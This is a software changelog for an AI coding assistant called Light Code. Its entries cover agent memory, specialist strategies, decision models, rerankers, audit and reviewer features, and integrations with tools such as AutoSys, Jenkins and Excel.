- **Fixed:** saving the Auditor / Anti Hallucinator settings reset the Memory switch. Suggestions show the gateway's whole error, and for a 404 that the model name is not available to the key.

## 0.235.0

- **The Auditor tells you what happened behind the scenes:** Report on this chat (and read_audit_log with action "roles") now goes request by request through everything Light Code did - each decision model choice with its probability, each reranker run (which search, what it put first with scores, what it set aside, or that it failed and the search kept its order), the memory kept, selected or used, specialists consulted, retried requests, compaction, denials, alerts and notes - so you can check it went the way you wanted.
- **Model for suggestions:** suggestions while typing can use a small, fast model of their own (Settings → Project), and the panel says why the last one did not appear. Reported: a large Gemini model never started answering within the time limit.

## 0.234.0

- **Memory as it grows:** past about 6,000 characters (40 entries), each request is given the remembered points that bear on it - by the reranker when one is set up - however old they are; the agent is told how many others there are. Up to 500 are kept, and an entry you added is never removed to make room.
- **The Anti Hallucinator always has the memory:** it is sent first to every new Anti Hallucinator process - after a handoff, a crash or a restart - not only when it changes.
- **Fixed: suggestions while typing with a Gemini model** (2.5 and later think by default): asked with thinkingBudget 0, and given 12 seconds.

## 0.233.0

- **Fixed: HTTP MCP servers and "unable to verify the first certificate" in Fire Code.** HTTP servers now go out through Light Code's own connection, which trusts the Windows certificate store and Settings → Network's certificate - as VS Code did. Each HTTP server can also have its own **CA certificate** file and a **Don't verify this server's certificate** option (with a plain warning). Also fixed: a connection told not to verify a certificate could share a connection that verifies, and the other way round.
- **Fixed: suggestions while typing did not appear with a thinking model** (such as Qwen3): it spent the whole time limit thinking. The suggestion now asks it not to think, and asks again without that option if the gateway refuses it.
- **DataFrames and complex objects in a debug session:** read_debug_session can open a variable up (its columns, attributes or items, a few levels deep, running nothing), and the new evaluate_in_debug_session evaluates an expression where the program stopped (df.head(50).to_string()) - it asks first, showing the exact expression. From Fire Code too, through VS Code.
- **Agents no longer stop on a passing search failure:** an embedding request that fails ("invalid request ... model not allowed") is asked again twice, and if it still fails, codebase and team skills search tell the agent how to carry on instead.
- **Memory:** Settings → Project → Memory. The Anti Hallucinator keeps the lasting corrections and guidance you give, every chat on the codebase is given them, and the Anti Hallucinator redirects the agent when it is about to go against one. Every entry can be edited or removed, and you can add your own.
- **Who worked on a task:** Report on this chat (Auditor panel), or read_audit_log with action "roles" - the main agent's model and mode, every specialist consulted with its model, time and failures, the decision model, the reranker and the reviewers.

## 0.232.0

- **A reranker** (such as BAAI's bge-reranker-v2-m3): add it under Providers as an OpenAI-compatible profile and choose it in Settings → Search → **Reranker**. It reads each thing a search found together with the question and puts the most relevant first, setting aside what does not fit. Used for:
  - **finding tools and skills** (search_docs) - and with no vector index, it ranks every tool and skill itself, in place of the word match;
  - **team skills search** and **codebase search** - more candidates are fetched and reordered, each result showing its relevance;
  - **with a decision model**, the per-chat skill and tool picks: the reranker narrows to the best ten and the decision model chooses among them.
- It finds the server's reranking path by itself (/v1/rerank, /rerank, TEI's /rerank, /v1/score - a base URL ending in /v1 is fine) and remembers it; **Test reranker** shows the order, the scores and where it answered. If it is slow or fails, a search keeps its own order and says so.

## 0.231.0

- **Which Chrome** (Settings → Agents → Web chat, once a server is chosen): **Your own Chrome** - the one you have open and are signed in to, which VS Code and Fire Code can share; it needs Chrome 144 or newer with remote debugging switched on once at chrome://inspect/#remote-debugging - or **A Chrome it starts** - a Chrome with its own profile where you sign in to the web chat once; one app at a time. Switching it rewrites that server's entry and restarts it.
- "Could not connect to Chrome ... DevToolsActivePort" now says what to do. It appeared once --autoConnect really took effect: before, options typed on one line were ignored and the server quietly started a Chrome of its own.
- **Fix it for me** no longer adds --autoConnect; which Chrome to use is your choice above.

## 0.230.0

- **Fixed for good: "cannot be used yet - its arguments must include --no-usage-statistics" with the options already there.** Options typed on one line under Arguments (or the whole command line typed into Command) are now split into separate arguments when the server starts, and the web chat reads them the same way - so what you typed works as you meant it, for any MCP server. A line with quotes or a backslash (a path with a space) is still passed exactly as typed. Checked with chrome-devtools-mcp's own option parser.
- **Fix it for me**: when the web chat says a Chrome DevTools server cannot be used yet, one button adds what is missing to that server's entry (each option on its own line, --autoConnect when it names no Chrome, npx pinned to the tested version) and restarts it.

## 0.229.0

- **Fixed: the web chat answered with a run of words like "chat_idprogresscompletionfinish".** The answer was read from the field that labels each event of the reply, because joined together those labels were longer than the short real answer. Such a field is never taken now, a chat's id ranks below ordinary words, and a capture saved earlier is read afresh - no need to capture again.
- **Fixed: Chrome DevTools options typed on one line were ignored.** Under Arguments each line is one argument, so a line such as "--autoConnect --no-usage-statistics --no-performance-crux" reached the server as one unknown option: it started a Chrome of its own (reported as "The browser is already running ... Use --isolated") and usage reporting stayed on. The web chat now refuses such a server and says to put each option on its own line, and the MCP form warns about it for any server. An earlier release had accepted one line - wrongly.
- "The browser is already running" now comes with what to do: give the server --autoConnect, on its own line, so every copy uses your own Chrome.
- **Test both ways** also shows what the reply was made of (its fields and sizes, never its text), to send if an answer still looks wrong.

## 0.228.0

- **The web chat works when its backend is on another site** (for example an api. address). Once you approve that address, questions go to it **directly** from inside the chat page, signed in as you - only that address. If the direct request is refused, Light Code falls back to the **chat window**: it types the question into the chat and sends it, as you would, and reads the answer from the page's own reply from the address you approved (or off the screen, and says so). A conversation id in the address may change; nothing else may.
- **Test both ways** (Settings → Agents → Web chat, beside Capture again) asks the web chat one short question directly and once through the chat window, and shows which works and how long each took.
- Tested end to end against the real chrome-devtools-mcp and Chrome, with the backend on another site.

## 0.227.0

- **Fixed: Capture in the web chat failed with "pageId: expected number"** on current chrome-devtools-mcp (1.x). The tab's id is now passed, an open web chat tab is recognised from Chrome's list (it was never found, so a new tab opened each time), and a reply that mentions the test phrase is read correctly. Tested end to end against the real chrome-devtools-mcp 1.13.0 and Chrome. A capture error now shows at once instead of the panel waiting.

## 0.226.0

- **The web chat works with internal sites on any address range.** The rule that refused a web chat (or npx's registry) resolving to a public-looking IP is removed - some organisations' internal sites resolve to ranges that look public. The backend address you approve stays the only one used; the panel shows where npx downloads from.

## 0.225.0

- **Fixed: the web chat panel said the Chrome server's flags were missing when they were there**, if the arguments were typed on one line or in the Command box. The command line is now read the way Windows reads it.

## 0.224.0

- **Choose which Chrome DevTools MCP server belongs to the web chat** (Settings → Agents → Web chat). Only that one is used for it and hidden from the assistant - its tools are replaced by `ask_web_chat` - and any other Chrome server you already use is left exactly as it is.

## 0.223.0

- **The web chat's Chrome DevTools MCP server may run through npx** when npm downloads from your organisation's registry (checked: it must be inside the network) and the version is pinned (e.g. `chrome-devtools-mcp@1.13.0`, not `@latest`).

## 0.222.0

- **Consult your organisation's web chat (such as Gemini) with `ask_web_chat`**, through your own Chrome and its Chrome DevTools MCP server. Set up once in Settings → Agents → Web chat: Light Code captures the chat's own request when you send a test phrase, and you approve the backend address it found - only that address is used afterwards. It cannot go outside your network: the request runs inside the chat page to that address only, the chat's address must be inside the network, the Chrome server must be a local install with its reporting to Google off, and the assistant never gets Chrome's own tools. Every consultation shows you the exact text first.

## 0.221.0

- **Choose what the decision model picks, per chat**: **Picks** beside the mode picker - off, skills, tools, or skills & tools. Skills only is often enough (a good skill names its tools) and is quicker. The chat keeps the choice, and so does a new chat started from it. It now also reads the two messages before your request, so a follow-up like "now do the same for production" is understood.
- **Fire Code monitoring triage** now sees the alerts themselves (the first ten, with their rows), not only the headline.
- **The startup bar shows short folder names** instead of whole temp paths; hover for the full path.

## 0.220.0

- **D3 is asked the way it is built to be asked.** D3 answers on its own decision API (`/v1/systemone`), not chat completions; Light Code now uses it, with a probability for every option. If your gateway puts D3 at another path, type it in Settings → Agents → Decision model → **Endpoint**; blank tries `/systemone` and falls back to chat completions for other decision models.
- **The decision model picks the skill and the tool too**, in any mode: switch it on for a chat with **Skills & tools** beside the mode picker; the chat keeps it, and so does a new chat started from it (+, a handoff, a new Fire Code tab). Before each reply it suggests the skill to read and the tool to use, as advice added to your message - at most 4 seconds, usually much less.
- **Fixed: a specialist could forget what it had been told earlier in the same reply** when another part of Light Code looked up the tool list at that moment; it now keeps its context.
- **More from a decision model**, each with its own switch: a first pass for the Anti Hallucinator (steps it is sure of are reviewed with the next one, never skipped), **decision steps** in the Strategy window (it picks which connector to follow), hand-over scores against a connector's contract, suggestions of a better-fitting specialist in Agent team, telling when a rewritten plan is new work, and (Fire Code) announcing monitoring alerts louder or quieter by whether they need you now - never quieter for red.
- Help updated throughout for the recent changes.

## 0.219.0

- **Decision models (such as D3 from vLLM Semantic Router).** Set one up under Providers as an OpenAI-compatible profile and choose it in Settings → Agents → Decision model. In Agent team mode it then sends each message to the specialist it picks, when it is sure enough (0.75 by default); a note above the message box says where it went, with **Answer it yourself** to take it back. It also judges strategy loop conditions (0.8 by default). **Test decision model** shows what your endpoint returns and what was read from it. With no decision model chosen, nothing changes.

## 0.218.0

- **Skills and Python tools load much faster** - the folders kept in step with a bucket especially. They are read in one go, in parallel (by the Rust helper where there is one, otherwise by Node), and a file that has not changed since the last load is not read again.
- **Suggestions while typing** (Settings → Appearance, off unless turned on). The chat's model suggests the rest of what you are typing, in grey: Tab takes the next word; Ctrl+Space, or Right arrow at the end, takes all of it; Esc hides it.
- **AutoSys dependencies and predecessors find conditions wherever the server puts them** - any spelling, one level down, or in raw JIL text. When a job shows none, the answer lists the fields the server returned, so a server that leaves the condition out is no longer reported as "no dependencies".

## 0.217.0

- **More AutoSys tools.** `autosys_run_stats`: how long a job usually runs (typical, average, fastest, slowest) and, for a job running now, an ETA in local time with the likely latest finish and a warning when it is running longer than usual. `autosys_usual_start`: when a job normally starts - from its run history, and for a job started by a dependency, worked out from its predecessors' definitions and run times. `autosys_predecessors`: every predecessor of a job, all the way up to the topmost jobs, with each one's status and whether its condition is met.

## 0.216.0

- **"+" keeps the strategy.** A new chat started from a chat that uses a strategy - "+", New chat, or a new Fire Code tab - now uses the same strategy, its loops starting fresh; pick another or press Stop using to change it. A chat with no strategy still gives a new chat with none.
- **A slow start no longer holds up your first message for minutes.** A message sent while the chat is still getting ready waits at most 20 seconds for skills and 45 for tools, then is answered with what has loaded; the rest is there for the next message.
- **The startup bar says which step is slow** - the skills or tools folder being read, or the Python step under way - and the log names every step that took more than two seconds.

## 0.215.0

- **Custom roles work with `ask_agent` and in strategies.** A role made in Settings → Agents was refused as "no such role" however it was assigned. It is now found by its id or its name, and the strategy tells the agent the id to use beside a custom role's name.
- **Following a strategy no longer fills up the main chat.** Each specialist already works in its own process with its own memory; now the hand-over between steps goes directly from one specialist to the next, and the main chat receives only each specialist's short summary. The full answers stay in the strategy record, readable with `strategy_history`.
- **A bar over the message box says what a chat is getting ready** when it starts or wakes up - each MCP server still starting, Python tools, skills, the model gateway's sign-in - with how long each has taken so far.
- **Hand off automatically**, beside Compact automatically under the token bar: when a chat reaches its context limit, the assistant writes a handoff and a new chat starts from it and carries on by itself. The old chat stays in History.
- **No step limit** (Settings → Approvals): let the agent run until it finishes, you press Stop, or it fails the same way three times in a row - with the Anti Hallucinator on, it is watched and steered as it goes. Scheduled runs keep their limit.

## 0.214.0

- **A strategy stays with its chat.** Each chat keeps its own strategy, or none - a new chat starts with none. It now comes back whenever the chat does: after the window reloads, when a Fire Code chat wakes from sleep or restarts after a crash (before, only reopening a chat from History brought the strategy and the plan back), and even when it was chosen before the first message was sent. A handoff still carries it into the new chat.
- **Every new topic follows the strategy.** The agent is told the strategy applies to each request in the chat, not only the first, and proposes a new plan through it for a new topic; that topic's back-and-forth loops start with their full number of rounds instead of finding the last topic's rounds used up.

## 0.213.0

- **Strategy: connect boxes, and a new kind of box.** A box in the Strategy window is now one step of the flow: connect it like a step - from its own dot on the right edge, or with Connect to... when it is selected - to a step or another box, and connect steps and boxes into it. What leads out of a box is followed only once every step inside has answered; what leads in is given to every step inside. Besides the parallel box there is **Add a box**, for a group of steps done one after another (in the order of the connectors between them, else as drawn); either kind can be switched on the right. A back-and-forth still joins two steps.
- **Instructions for each step take `@` files.** The instructions box of a strategy step is larger and works like the message box: type `@` to pick a workspace file or folder, and its contents are attached each time that specialist is asked, with the same confinement and deny list as in the chat. The files named are listed under the box. Left empty, the main agent still decides what to ask that step.
- **Chats start answering sooner after a crash or a restart.** Every chat remembers what each MCP server offered, in one file shared by the codebase's chats, so a newly started chat offers those tools at once and replies without waiting for every server to start; a server keeps starting in the background and a call to one of its tools waits for it. A server with nothing remembered is waited for at most 45 seconds. Each MCP server is also started once per chat now: a message sent while the servers were still starting used to start each of them a second time. The agent log names whatever is slow to start with a `[startup]` line.

## 0.212.0

- **`@` finds folders by name.** Typing `@reports` now offers the `reports/` folder and the files in it, even when no file name contains the word; choosing a folder keeps the picker open inside it, and typing a path such as `@src/reports/` searches inside that folder.
- **Holds on through a slow or unreliable network.** A connection to the model gets a minute to come up instead of ten seconds, and a reset connection, a slow name lookup or a timeout is now tried again by itself ("Retrying in Ns", with the reason). Before, these errors were reworded in a way that hid what they were, so none of them was ever retried and the reply failed at once.
- **The first reply of a chat comes sooner.** Python tools, skills, the gateway sign-in and its connection are prepared as soon as the chat opens, while you type, and the first message no longer waits for them one after another. The search tool's list of indexes is kept for five minutes instead of being fetched on every message.

## 0.211.0

- **Charts and pivot tables in Excel.** `excel_chart` creates, changes, lists and deletes charts from data in a sheet - column, bar, line, pie, doughnut, area, scatter, bubble, radar, and on Excel 2016 or later histogram, pareto, waterfall, treemap, sunburst, box-and-whisker and funnel - with titles, axis titles, legend, data labels, number format, and combo charts (series of different types, a secondary axis). It can take a picture of a chart so the assistant checks it shows what you asked, and reports which cells each series plots. `excel_pivot_table` builds pivot tables from column headings - rows, columns, filters, values (sum, count, average, max, min and more, or as a percentage of the total, row or column) - on a new sheet, optionally with a pivot chart, and returns the numbers; it also reads, refreshes and deletes them. The approval shows the data's headings and flags any name that is not one. Both ask every time and leave the workbook unsaved.
- **A Files button in the chat header** lists the files in the folder the agent works in, newest first - made for folders of reports and workbooks with no git. "This chat" shows what this conversation made or changed (with the tool and the reason it gave), each row says the kind, size, when it changed and a line about its content, and opening a row shows more (line counts, a workbook's sheets, the start of its text) with Open, Show in folder and Mention in message.
- **The assistant can set up DevOps connections for you** (`devops_setup`): Confluence, Jira, Bitbucket, Jenkins and AutoSys. It gathers the settings, you approve them, then a password box takes the token or password straight to secure storage - the assistant never sees it. It builds technical values itself, such as the `Basic <base64 of user:password>` sign-in an AutoSys API gateway forwards, saves exactly as Settings → DevOps does, and runs Test connection. Forms can now have password fields, whose values are never given to the assistant.

## 0.210.0

- **Choosing a Gemini model works.** The model list loads as soon as a base URL and key are entered, with no model chosen first; every page of Google's catalogue is read (newer models such as Gemini 4 were past the first page), and only models that can chat are listed. If the list cannot load, the reason is shown under the dropdown instead of in the chat, and the dropdown no longer sits on "Loading…". Test Connection shows its reason in its own result the same way.
- **Gemini no longer refuses a tool schema over `propertyNames`.** The schema cleanup for Gemini (used by GitHub Copilot models and the specialists' Rust process) now keeps only the keywords Gemini accepts, instead of removing a list of known-bad ones.
- **Spent API credit is reported at once.** Gemini answers "prepayment credits are depleted" with HTTP 402 and RESOURCE_EXHAUSTED; that was retried three times as if it were an overload. A 402 or a billing message is now shown straight away.

## 0.209.0

- **Tables, charts and diagrams stay compact in a wide window.** Tables are as wide as their content instead of the whole reply, and a chart or diagram that asks for no size is drawn at most "large" (680 pixels) instead of full width - so in Fire Code they no longer stretch across the screen, while the text beside them still uses the full width. Nothing changes in VS Code's narrow panel.

## 0.208.0

- Internal: the pieces Fire Code's agent-to-agent requests and other-hub inspection are built on; nothing changes in VS Code itself.

## 0.207.0

- **Ready for Gemini through an OpenAI-compatible gateway** (Gemini 3, 4 and later; nothing changes for Qwen or any other model on the same wire). Thought signatures are kept and sent back with every tool call - Gemini refuses the next request without them - including in chats reopened from History. Tool schemas are sent in the form Gemini accepts, with limits and defaults kept in the descriptions and free-form objects (such as `call_tool`'s arguments) offered as JSON text and turned back for the tool. Tool calls are kept however Gemini ends its stream, its thoughts are shown when Thinking is on, and a few lines of guidance cover its habits with tools. Every tool parameter now has a description.
- **A tool call is no longer lost when a stream ends without saying "tool_calls"**, and when a model sends several calls at once it is told which ones did not run.
- **A new chat with a handoff carries on by itself**: its first turn starts at once, with nothing to send.

## 0.206.0

- **A search connection's type now has to match its server.** Test connection speaks the type the connection is set to (it used to test everything as OpenSearch), each connection in Settings → Search shows its type, and indexing into the wrong kind of server says so - "answers like OpenSearch, but this connection's type is Qdrant" - instead of only "Could not read collection ... (HTTP 400)", which read like a bad index name.
- **Skill warnings are logged once**, when they change, not again on every reload after a bucket sync.

## 0.205.0

- **Checked contracts.** A connector's **Required items** (one per line) are checked after every hand-over: the specialist is told the format, and Light Code asks it again - twice at most - for any it left out before anything moves on. The main agent is told if a hand-over is still incomplete; the exchange log marks each contract kept or what was missing. **The agent proposes contracts** for connectors without one (`set_strategy_contracts`), and you approve each change.
- **Help is up to date**: checked contracts and agent-proposed contracts, editable observer instructions, the Rust helper in the Windows Node host and its two agent modes, and the Settings tabs as they are now (Team reviews, Add-ons, Strategy beside the mode picker).

## 0.204.0

- **A chat reopened from history keeps its strategy and its plan.** Both were dropped when a chat was read back from disk, so after reopening one the agent no longer followed either. **The record of what passed between specialists holds what the main agent asked**, not the specialists' own instructions, so it no longer reaches the main agent's context. A strategy is now tested end to end against a running host - set, followed, its rounds counted and the last refused, recorded, explained, and reopened - with specialists in the host and in their own Rust processes.

## 0.203.0

- **The agent now knows the strategy in every mode**, from your next message: it was given only in Agent team mode, so with Auto selected it was never told. The Strategy button shows in every mode once a specialist is assigned. **Fixed: a scheduled run removed the chat's plan and strategy** - it put the conversation back afterwards but not those two. **New chat with handoff keeps the strategy.** The window lists every contract when nothing is selected.

## 0.202.0

- **The Strategy window opens as its own editor tab**, with room for the chart (also: "Light Code: Open Strategy (Agent team)"). The side panels narrow in a narrow window.
- **Agent team mode no longer needs the expert**: any assigned specialist enables it.
- **Help knows strategies**: ask Light Code how to draw one, connect steps, set a back-and-forth, use a parallel box or see what the specialists agreed (`light_code_help`, topic Strategy).
- **Connecting steps is easier to find.** Select a step and press **Connect to…**, then click the step it should lead to (connect them again the other way for a back-and-forth). Dragging from the dot still works. An empty chart lists the steps to follow.

## 0.201.0

- **Code mode is gone; Auto is the default.** Auto has the same tools; a chat or setting that used Code opens as Auto.
- **Strategy** (Agent team mode, beside the mode picker): draw how the main agent uses its specialists - click a role to add it as a step, drag to arrange, drag from a step's dot to another to connect them. A two-way connector is a back-and-forth (the programmer works, the tester checks, and back) that repeats until a condition you write is met, or at most N rounds. A step can be read-only - it cannot change anything. Strategies are saved and reusable; each chat uses one or none. With one in use, the agent first proposes a plan that follows it, and Light Code counts each loop's rounds from the consultations that ran, asks the judging role for a verdict, and stops a loop at its maximum.
- **Each step can carry your instructions** (the ✎ on it), sent to that specialist whenever it is consulted under the strategy; a step without them is left to the main agent's plan. **The window shows what is running**: the step at work glows, the Now panel names it with each loop's round and verdict, and the Strategy button shows who is working.
- **Parallel boxes**: draw a box and drop steps into it; those specialists are consulted at the same time, each in its own process (`ask_agents`). **Contracts**: a connector can say what passes along it, and both specialists are told. **What passed between them**: every consultation under the strategy - what was asked, answered, the loop's round and verdict - is kept with the chat and shown in the window per step or connector; "Ask the agent why" has the main agent explain it from that record (`strategy_history`). Approvals from specialists working in parallel are shown one at a time.
- **Each specialist works in its own process with its own context**, in every mode: it remembers earlier questions in the chat, and near its context limit it writes its own key points and starts a fresh session with them. The main agent sees only its answers. Its tool calls run through your approvals, and the prompt names which specialist is asking.
- **The Auditor's and Anti Hallucinator's instructions can be edited** (Settings → Project), with Reset to default; the reply format they must follow is always added, so an edit cannot break them.

## 0.200.0

- **Team admins and owners' approval** (Settings → Project → Team admins, kept in the team's OpenSearch index): the first admin list saved for a project wins, and after that only an admin can change it - read-only for everyone else. Ids are Windows user ids, never names. Whoever creates a skill or tool owns it; a change by anybody else is not written but sent to the owner or an admin, and nobody - its author included - uses it until it is approved. **Settings → Team reviews** (admins, and owners with something to decide) lists what waits, for how long, with the diff, to approve and publish or reject.
- **Auditor** (Settings → Project, per project): records everything the agent does - your requests, its reasoning, every tool call, every approval with the literal action you were shown, every result, how each turn ended - to a journal on this machine with secrets removed, and to your own OpenSearch index (`light-code-audit-<you>`) when OpenSearch is connected. It tells you at once when the agent does something dangerous or not allowed (a command marked risky, a change outside the workspace, a refused path, a tool outside the mode) - a warning notification. With a model chosen it also reviews each batch of steps and raises its own alerts.
- **Anti Hallucinator** (Settings → Project): watches the agent's reasoning and results, and when it states something the evidence does not support, contradicts a result, drifts from what you asked or loops, sends it a short note at its next step - shown in the chat as the reviewer's, never counted as your words, granting no permission.
- **Each runs as its own process with its own context and its own model** (Rust: `fire-fs watch`), using the chosen profile's auth and certificates exactly as the chat does. Every reply carries the observer's running notes, so near its context limit a fresh process starts from them - nothing has to be written when the context is full. A process that keeps failing is stopped and said so; recording never depends on it.
- **`read_audit_log`**: agents can read the audit record back for later analysis - a summary (counts by tool and day, alerts, sessions), then the records with filters; rows go straight into the dataframe tool.

## 0.199.0

- **A crashing Python tool no longer crashes the agent.** When `python.exe` crashed (Windows' "stopped working"), the next request written to the dead worker raised an error nothing listened for, and that ended the whole agent. Every program Light Code starts now has that error handled, and the agent logs a stray error and keeps running instead of stopping. The failed call says why the worker crashed - the Windows code in words and Python's last lines (`PYTHONFAULTHANDLER` is on for tools).
- **Nothing typed or done is lost to a crash.** The conversation is saved during a turn - after your message and after each tool result - not only when it ends, and the message you are typing is kept by the agent as well as the page, so a restart on a new port brings it back.
- **Tokens burned by each team member**, in Settings → Usage: input, output and cached tokens by person - with each person's share, a trend line and their models - and by model, against the previous period. The providers' own counts (estimated, and said to be, where a provider gives none). Recorded only into the team's usage store, like the rest of the dashboard: counts and the model, never the text. `usage_stats` can return them as rows.

## 0.198.0

- **The token bar shows the real count.** It read 175k of 262k while the gateway refused the request as too long: the bar was a 4-characters-per-token estimate, and code, JSON, paths and logs take more tokens than that. OpenAI-compatible gateways and vLLM are now asked for their count (Anthropic and Gemini already send it), the bar shows it after every reply, and it corrects the estimate for that model - so the bar, and the point where compaction starts, follow what the model really holds. A refusal that states the prompt's size corrects it too. A gateway that rejects the usage request is asked again without it.
- **AutoSys patterns use `=@`**: `JOB*UK` is sent as `filter=name=@JOB*UK`. It was sent as `name==JOB*UK`, an exact match, and found nothing. A single job name keeps `==`.
- **Export and import AutoSys on its own**: a new **AutoSys** section carries the site, addresses, gateway, test job and read-only setting - not your user name or any secret. Imported alone it replaces only the importer's AutoSys settings. DevOps now covers Confluence, Jira, Bitbucket, Jenkins and the team repository.

## 0.197.0

- **Underscores in replies are kept.** `job_status_flag`, `PAY_*_USD`, `__init__` and other names with underscores lost them in a formatted reply, read as italics or bold. An underscore inside a word, or around a single dunder name, is now text; `_this_` and `__these words__` still emphasise.
- **Skills and Python tools record who saved them last** (`updated_by:` / `__updated_by__`), beside the author, version and time they already carried. The author stays whoever wrote it.

## 0.196.0

### Patch Changes

- Help: deleting a monitor’s history older than a number of days.

## 0.195.0

### Patch Changes

- Help: a check chosen in Fire Code’s monitoring History shows its whole grid straight away.
- Fire Code monitoring: the team index can hold a check's whole grid (`writeGrid`, `grid`, a `hash` field added to existing indexes), so every member sees every row.

## 0.194.0

### Patch Changes

- Fire Code's Rust tools (`find_files`, `grep_files`, `big_file` search, `query_table`, `query_sqlite`, `dataframe`) take `records: true` and answer as a JSON list of records, so a monitor can use them directly; `monitor_create` and `monitor_check_tool` say which source to prefer.
- The team monitoring history can delete one of this person's checks.

## 0.193.0

### Patch Changes

- Fire Code monitoring: the team history can be read for one day (`until` on the history query).
- Fire Code monitoring: `probe` - whether a monitor's tool can run on this computer, by the same lookup a check uses (`monitorToolHere`), without running it.

## 0.192.0

### Patch Changes

- Fire Code monitoring: a monitor that is a copy from the team’s bucket or team repository can be changed and deleted from the dashboard - this host writes the change to the bucket or commits it to the repository, and a deletion uses the same "Delete everywhere" as Settings → Skills.
- Settings → Python → **Check for new team tools** pulls the team’s bucket tool folders and the team repository now and reloads, so a colleague’s new tool is offered for approval at once instead of at the next 15-minute sync.
- The Python tab shows the tools already approved straight away (“Starting Python…”) instead of waiting for uv and Python to start.
- Fire Code monitoring: the template for a monitoring tool called another tool with a dict (`call_tool("x", {...})`), a `TypeError` before the call left the tool - it uses keyword arguments now. The guidance prefers Polars to pandas, and `monitor_check_tool` says whether Polars is installed.

## 0.191.0

### Patch Changes

- Fire Code monitoring: a monitoring tool that calls another Python tool more than once now works in the background check. The worker forgot which tool was running after the first nested call, so later calls were judged against the wrong tool and refused - which read as an approval problem.
- Trying a monitor in a chat (`monitor_create`, `monitor_check_tool`) runs its tool’s calls under the same rule as the background check, so a monitor that passes in the chat also passes when Fire Code runs it.
- `monitor_create` makes a **personal** monitor when nobody said who it is for and the team’s OpenSearch history is not set up, instead of refusing over a missing setting.

## 0.190.0

### Patch Changes

- Test connection Details now lead with **Likely cause** - the failing step in plain words - for every DevOps product. AutoSys says when its server pages an answer, so a pattern that found only some jobs explains itself.
- Python tools may call the built-in reading tools they declare in `__tool_calls__` (approved with the tool, and still asked per call in a chat).
- Fire Code monitoring: team history in OpenSearch, schedules by time of day, alert history and explanations, `monitor_history`.
- Fire Code monitoring: the agent tools (`monitor_create`, `monitor_status`, `monitor_show`, `monitor_control`) and the background executor they run in. Nothing changes outside Fire Code.

## 0.189.0

### Minor Changes

- **AutoSys on a server with its own addresses.** A pattern such as `JOB*UK` now works where the server has no pattern status address: the matching jobs are listed and each one's status read in turn (one job falls back to a definition carrying its status). Test connection passes on the job list too, and a 404 says what to do next.
- **The assistant finds and keeps the addresses.** `autosys_check_addresses` tries the saved addresses, the usual layouts (`/v1`, `/AEWS`, `/AEWS/v1`, `/api/v1`) and anything read on the office wiki, with a job you name, and shows what each answered. `autosys_set_addresses` saves the working ones after you approve - always asked, each changed address tried live in the prompt, paths on your own site only, never in a schedule or with read-only access.
- **Share them with the team**: Settings → Export → **AutoSys addresses** carries only `autosys.paths`; importing it changes nothing else of the importer's.

## 0.188.0

### Patch Changes

- Help: how to run and debug a branch opened in Fire Code.
- **Copying a folder into a new branch folder.** `branches.copyFiles` now takes folders as well as files - for example an uncommitted `.vscode` - copying only what the branch does not already have. Help explains .vscode and virtualenvs in branch folders (a venv is never copied: it records absolute paths).

## 0.187.0

### Patch Changes

- **A repository with no commits yet now says so** when you open a branch, instead of showing an empty list and an empty "starting from" box. Git makes a branch with the first commit, so make one (Commit and push, or ask the agent) and the branches appear. Make branch is also disabled, with the reason on hover, whenever there is nothing to start from.

## 0.186.0

### Patch Changes

- **A new branch starts from the main branch by default.** In VS Code's New branch… and Fire Code's New chat on a branch, the "starting from" choice now defaults to the repository's main branch - the one the remote marks as default, else main, else master - instead of whatever branch is checked out. Any other branch can still be picked; the list marks the main branch and the one the codebase is on.

## 0.185.0

### Minor Changes

- **Several branches of one repository at once.** VS Code: **Light Code: Open Branch in New Window** (also a branch button in Source Control) opens a branch - existing, fetched from the remote, or new - in its own folder beside the repository and its own VS Code window, where running, debugging, terminals and Light Code all use that branch. **Light Code: Branches** lists the branch folders with their state and closes one safely. Fire Code: **New chat on a branch…** opens a branch as a chat tab working in its own folder; each tab shows its chat name with the branch underneath (trimmed when long, keeping a Jira key whole, full name on hover) and renaming a chat never changes its branch; **Close branch…** removes the folder. Git keeps it safe: one branch in one folder at a time, a close checks for uncommitted and unpushed work first, and the branch itself is never deleted. Optional per project: files to copy into a new branch folder (such as .env) and a setup command (such as pnpm install), run once. Commands and debug sessions get LIGHT_CODE_BRANCH and LIGHT_CODE_PORT_OFFSET so two branches can run at once. Codebase instructions, settings and approvals are shared by a repository's branches.

## 0.184.0

### Minor Changes

- **Create, copy and change Jenkins jobs.** `jenkins_write_job` creates a job, copies an existing job into a new one, or changes a job - most often its parameters: add one, change a default, its choices or its description, or remove one (string, text, boolean and choice parameters). Anything else - script path, branch, schedule, agent label - is an exact edit of the job's configuration. "A job like platform/api but with a hotfix branch parameter" is one copy with new parameters. It always asks first, showing the diff of the configuration Jenkins will be sent, and cannot be set to always allow. It never deletes a job, never creates or copies over an existing one, refuses to save if the job was edited on Jenkins after you were shown the change, and is removed by "My access is read-only".

## 0.183.0

### Minor Changes

- **New skills and tools are for the team by default.** The assistant no longer asks; a skill or tool becomes personal only when you say so ("just for me", "keep it private").
- **Delete everywhere.** Each skill (Settings → Skills) and tool (Settings → Python) has **Delete everywhere**: the first press lists exactly what will go - every copy on this computer, the objects in each S3 bucket folder and its files in the team repository - and the second removes them. Bitbucket cannot delete a file through its REST API, so each repository file is replaced by a one-line "deleted by you on <date>" marker; history keeps the old version, and every Light Code treats it as gone - colleagues' unchanged copies in folders Light Code syncs are removed at their next sync, while a copy someone changed or keeps in their own project folder is reported in red rather than removed. The repository goes first, and if it refuses (someone changed the file meanwhile) nothing else is removed. Writing a new one of the same name brings it back. A button only - the assistant cannot delete for the team; on a shared server only an admin can.

## 0.182.0

### Minor Changes

- **Choose "Only me" or "The team" when a skill or Python tool is created.** The assistant asks who it is for (unless you said). **Only me** keeps it in your personal folder on this computer (%LOCALAPPDATA%\light-code\personal), used in every project in VS Code, Fire Code and the Node host, and never uploaded to a bucket, committed to the team repository or sent to the team skills pool. **The team** saves it where your team shares - the team repository and/or the bucket folder marked "Publish". The approval prompt says which before anything is written, and updating one keeps it where it is. Personal skills are marked **only you** in Settings → Skills and can be removed there. Not offered on a shared Node server.

## 0.181.0

### Minor Changes

- **New skills and Python tools are saved outside the project while the team repository is on**, in a folder of the repository's own (the panel shows the path), so they never land in the project's git. A folder you chose in Settings → Skills or Settings → Python, or an S3 bucket folder marked "Publish", still takes precedence. Skills and tools already in the project's .lightcode folders keep loading and are still committed.
